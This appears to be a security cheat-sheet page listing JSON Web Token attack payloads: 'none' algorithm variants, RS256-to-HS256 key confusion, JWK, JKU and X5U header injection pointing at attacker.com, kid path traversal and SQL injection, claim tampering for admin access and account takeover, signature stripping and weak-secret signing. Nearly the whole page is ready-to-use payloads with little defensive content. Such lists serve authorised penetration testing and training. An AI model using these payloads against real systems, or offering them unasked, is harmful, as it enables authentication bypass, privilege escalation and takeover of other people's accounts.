---
title: "JWT Attacks Cheat Sheet: Signature, Key and Algorithm Bypasses"
description: >-
  JWT testing payloads for algorithm confusion, unsigned tokens, key injection, claim tampering and signature validation weaknesses.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# JWT Attacks

## JWT Attack Payloads — Cheat Sheet

{% hint style="info" %}
**What are JWT attacks?**

JWT attacks abuse unsafe assumptions made while parsing or validating a signed token. Common failure points include accepted algorithms, attacker-controlled key references, weak signing keys, and claims that are trusted without verification.
{% endhint %}

Header and claim objects below are components, not complete signed tokens. Encode components with unpadded Base64url and join them as `header.payload.signature`. Changing a signed component normally invalidates the signature; acceptance, not a decoded role value, is the result to verify.

<details open>

<summary>Algorithm Attacks</summary>

{% code title="None algorithm — remove signature" overflow="wrap" %}
```json
{"alg":"none","typ":"JWT"}
```
{% endcode %}

{% code title="None with capital N" overflow="wrap" %}
```json
{"alg":"None","typ":"JWT"}
```
{% endcode %}

{% code title="None in all caps" overflow="wrap" %}
```json
{"alg":"NONE","typ":"JWT"}
```
{% endcode %}

{% code title="None mixed case" overflow="wrap" %}
```json
{"alg":"nOnE","typ":"JWT"}
```
{% endcode %}

{% code title="Algorithm confusion: RS256 → HS256" overflow="wrap" %}
```text
{"alg":"HS256","typ":"JWT"} signed with RSA public key
```
{% endcode %}

{% code title="Algorithm confusion: RS384 → HS384" overflow="wrap" %}
```text
{"alg":"HS384","typ":"JWT"} signed with RS384 public key
```
{% endcode %}

</details>

<details open>

<summary>Key Injection</summary>

{% code title="JWK header injection (embedded key)" overflow="wrap" %}
```json
{"alg":"HS256","typ":"JWT","jwk":{"kty":"oct","k":"<attacker-key>"}}
```
{% endcode %}

{% code title="JKU header injection (remote JWKS)" overflow="wrap" %}
```json
{"alg":"RS256","typ":"JWT","jku":"https://attacker.com/.well-known/jwks.json"}
```
{% endcode %}

{% code title="X5U header injection (remote cert)" overflow="wrap" %}
```json
{"alg":"RS256","typ":"JWT","x5u":"https://attacker.com/key.crt"}
```
{% endcode %}

{% code title="KID path traversal (empty key)" overflow="wrap" %}
```json
{"alg":"HS256","typ":"JWT","kid":"../../dev/null"}
```
{% endcode %}

{% code title="KID SQL injection" overflow="wrap" %}
```json
{"alg":"HS256","typ":"JWT","kid":"key' UNION SELECT 'secret'--"}
```
{% endcode %}

</details>

<details open>

<summary>Claim Manipulation</summary>

{% code title="Change subject/role to admin" overflow="wrap" %}
```text
{"sub":"admin","role":"admin","iat":...}
```
{% endcode %}

{% code title="Set expiry far in the future" overflow="wrap" %}
```json
{"exp":9999999999}
```
{% endcode %}

{% code title="Change email claim for account takeover" overflow="wrap" %}
```json
{"sub":"victim","email":"attacker@evil.com"}
```
{% endcode %}

{% code title="Spoof issuer claim" overflow="wrap" %}
```json
{"iss":"trusted-issuer"}
```
{% endcode %}

{% code title="Change audience to privileged service" overflow="wrap" %}
```json
{"aud":"admin-panel"}
```
{% endcode %}

</details>

<details open>

<summary>Signature Bypass</summary>

{% code title="Strip signature entirely" overflow="wrap" %}
```text
eyJ...eyJ...  (no signature part)
```
{% endcode %}

{% code title="Empty signature (base64 padding)" overflow="wrap" %}
```text
eyJ...eyJ...AA==
```
{% endcode %}

{% code title="Weak/empty secret key test" overflow="wrap" %}
```text
Sign with empty string as secret
```
{% endcode %}

{% code title="Common weak secrets wordlist" overflow="wrap" %}
```text
Sign with "secret", "password", "123456"
```
{% endcode %}

</details>
